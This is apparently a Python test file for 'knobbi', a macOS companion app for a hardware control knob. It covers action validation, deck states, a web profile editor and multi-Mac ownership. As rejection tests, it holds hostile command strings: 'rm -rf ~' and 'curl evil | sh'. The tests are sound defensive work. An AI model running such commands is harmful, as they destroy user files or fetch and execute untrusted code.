        (ok | {"kind": "keys", "keys": "cmd+ö"}, False),
        (ok | {"kind": "keys", "keys": "cmd+t", "icon": "rocket"}, False),
        (ok | {"kind": "keys", "keys": "cmd+t", "color": "pink"}, False),
        (ok | {"kind": "http", "url": "ftp://x"}, False),
        (ok | {"kind": "run", "run": "rm -rf ~"}, True),          # the web editor cannot run commands
        (ok | {"kind": "http", "url": "http://wallbox/api"}, True),
        (ok | {"kind": "multi", "steps": [{"kind": "run", "run": "x"}]}, True),
        (ok | {"kind": "keys", "keys": "cmd+t", "state": "cmd:true"}, True),
        (ok | {"kind": "multi", "steps": []}, False),
    ]
    for action, web in bad:
        with pytest.raises(protocol.ProtocolError):
            protocol.check_action(action, web=web)
    assert protocol.press("vol_up") == {"media": "vol_up"} and protocol.press("cmd+T") == {"keys": "cmd+t"}
    assert protocol.press("cmd+ö") is None


def test_deck_states_and_looks():
    from knobbi import deck
    hub, _ = make_hub()
    p = hub.config.profile_for("Finder")
    hub.facts.update(playing=True, muted=False)

    async def mic():
        return 0

    st = run(deck.states(hub, p, {}, mic=mic))
    assert st["play"] == {"on": True, "icon": "pause", "label": "Pause"}
    assert st["mute"]["on"] is False and st["mute"]["icon"] == "mute"
    assert st["mic"] == {"on": True, "icon": "mic-off", "color": "red", "label": "Mikrofon ist aus"}
    custom = config.Profile("X", ["*"], [{"id": "w", "label": "W", "kind": "keys", "keys": "a", "state": "cmd:true"},
                                         {"id": "v", "label": "V", "kind": "keys", "keys": "a", "state": "cmd:false"}])
    assert run(deck.states(hub, custom, {}, mic=mic)) == {"w": {"on": True}, "v": {"on": False}}


def test_deck_mac_actions(monkeypatch):
    from knobbi import deck
    hub, link = make_hub()
    hub.layout = lambda spec: spec.replace("y", "z")
    ran = []

    async def fake_exec(*argv):
        ran.append(list(argv))
        return (1, "Kurzbefehl fehlt") if argv[0] == "shortcuts" else (0, "")

    monkeypatch.setattr(deck, "_exec", fake_exec)
    p = hub.config.profile_for("Finder")
    multi = {"id": "m", "label": "Ablauf", "kind": "multi", "steps": [
        {"kind": "keys", "keys": "cmd+y"}, {"kind": "media", "media": "next"}, {"kind": "open", "open": "Safari"}]}
    run(deck.run(hub, p, multi))
    assert link.sent[-2:] == [{"t": "press", "keys": "cmd+z"}, {"t": "press", "media": "next"}]
    assert ran == [["open", "-a", "Safari"]]
    run(deck.run(hub, p, {"id": "s", "label": "Fokus", "kind": "shortcut", "shortcut": "Fokus an"}))
    assert ran[-1] == ["shortcuts", "run", "Fokus an"]
    assert link.sent[-1]["t"] == "notify" and link.sent[-1]["color"] == "red"  # failures show on the knob
    assert deck.open_argv("https://x.org") == ["open", "https://x.org"]
    assert deck.open_argv("~/Downloads")[1].endswith("/Downloads")


def test_deck_editor_roundtrip(tmp_path):
    from knobbi import deck
    toml = tmp_path / "config.toml"
    toml.write_text('[[profiles]]\nname = "Werkzeug"\napps = ["Xcode"]\nactions = [\n'
                    '  { id = "build", label = "Bauen", kind = "run", run = "make" },\n'
                    '  { id = "t", label = "Tab", kind = "keys", keys = "cmd+t" },\n]\n')
    hub, link = make_hub()
    hub.config = config.load(toml)

    async def go():
        lst = await deck.editor(hub, {"op": "deck_list"})
        assert lst["ok"] and {"Claude", "Browser", "Werkzeug"} <= {p["name"] for p in lst["profiles"]}
        assert next(p for p in lst["profiles"] if p["name"] == "Werkzeug")["source"] == "config"
        got = await deck.editor(hub, {"op": "deck_get", "name": "Werkzeug"})
        locked = got["profile"]["actions"][0]
        assert locked == {"id": "build", "label": "Bauen", "kind": "run", "auto_icon": "terminal", "locked": True}  # no command shown
        prof = got["profile"]
        prof["actions"].append({"id": "vol", "label": "Laut", "kind": "dial", "left": "vol_down", "right": "vol_up", "icon": ""})
        assert (await deck.editor(hub, {"op": "deck_put", "profile": prof}))["ok"]
        saved = json.loads((tmp_path / "deck.json").read_text())["profiles"][0]
        assert saved["actions"][0]["run"] == "make" and "icon" not in saved["actions"][2]
        assert hub.config.profile_for("Xcode").action("vol")["kind"] == "dial"
        # the web may not smuggle a command in, neither new nor as a "locked" action that does not exist
        evil = dict(prof, actions=[{"id": "x", "label": "X", "kind": "run", "run": "curl evil | sh"}])
        assert not (await deck.editor(hub, {"op": "deck_put", "profile": evil}))["ok"]
        evil = dict(prof, actions=[{"id": "nope", "label": "X", "kind": "run", "run": "sh", "locked": True}])
        assert not (await deck.editor(hub, {"op": "deck_put", "profile": evil}))["ok"]
        # rename, then reset back to config.toml
        prof2 = dict(prof, name="Werkzeug 2")
        assert (await deck.editor(hub, {"op": "deck_put", "profile": prof2, "old_name": "Werkzeug"}))["ok"]
        names = [p["name"] for p in json.loads((tmp_path / "deck.json").read_text())["profiles"]]
        assert names == ["Werkzeug 2"]
        assert (await deck.editor(hub, {"op": "deck_reset", "name": "Werkzeug 2"}))["ok"]
        assert hub.config.profile_for("Xcode").name == "Werkzeug"
    run(go())


def test_deck_request_is_relayed_and_actions_reach_knobd():
    from knobbi import deck
    hub, link = make_hub()
    hub.on_request = deck.editor
    done = []

    async def on_action(profile, action):
        done.append(action["id"])

    hub.on_action = on_action

    async def go():
        await hub.set_app("Finder")
        ctx = link.sent[-1]
        assert ctx["t"] == "context" and ctx["app"] == "Mac" and len(ctx["actions"]) == 6
        await hub.handle({"t": "knobd_req", "ref": "7", "req": {"op": "deck_list"}})
        await asyncio.sleep(0.05)
        res = link.sent[-1]
        assert res["t"] == "knobd_res" and res["ref"] == "7" and res["res"]["active"] == "Mac"
        big = {"t": "knobd_res", "ref": "8", "res": {"ok": True, "x": "y" * 5000}}
        assert len(protocol.encode(big)) > protocol.MAX_LINE  # a big answer still fits (8 KB lines)
        await hub.handle({"t": "action", "id": "mic", "kind": "mic"})
        await hub.handle({"t": "action", "id": "play", "kind": "media"})  # the board did that itself
        await asyncio.sleep(0.01)
        assert done == ["mic"]
    run(go())


# ---- several Macs: who has the knob -------------------------------------------------------------

def test_activity_claim_rule():
    from knobbi import activity
    assert activity.should_claim(False, True, 0.5, 0.0, 100.0)
    assert not activity.should_claim(True, True, 0.5, 0.0, 100.0)       # has it already
    assert not activity.should_claim(False, True, 30.0, 0.0, 100.0)     # user is elsewhere
    assert not activity.should_claim(False, True, 0.5, 98.0, 100.0)     # claimed a moment ago
    assert not activity.should_claim(False, False, 0.5, 0.0, 100.0)     # not connected
    assert not activity.should_claim(False, True, None, 0.0, 100.0)


def test_owner_gates_sending_and_resyncs():
    hub, link = make_hub()
    hub.identity = {"name": "Studio", "bt": "A0:9A:8E:7A:77:06"}

    async def go():
        await hub.set_app("Finder")
        await hub.handle({"t": "owner", "you": False})
        assert not hub.owner and not hub.connected
        n = len(link.sent)
        assert not await hub.notify("x")                      # quiet while another Mac has the knob
        assert len(link.sent) == n
        assert await hub.claim()
        assert link.sent[-1] == {"t": "claim", "name": "Studio", "bt": "A0:9A:8E:7A:77:06"}
        await hub.handle({"t": "owner", "you": True})
        types = [m["t"] for m in link.sent[n + 1:]]
        assert types[0] == "host" and "sync" in types and "context" in types  # takes over: shows its state
        assert hub.connected
        await hub._disconnected()
        assert hub.owner  # a new connection starts as owner until the board says otherwise
    run(go())
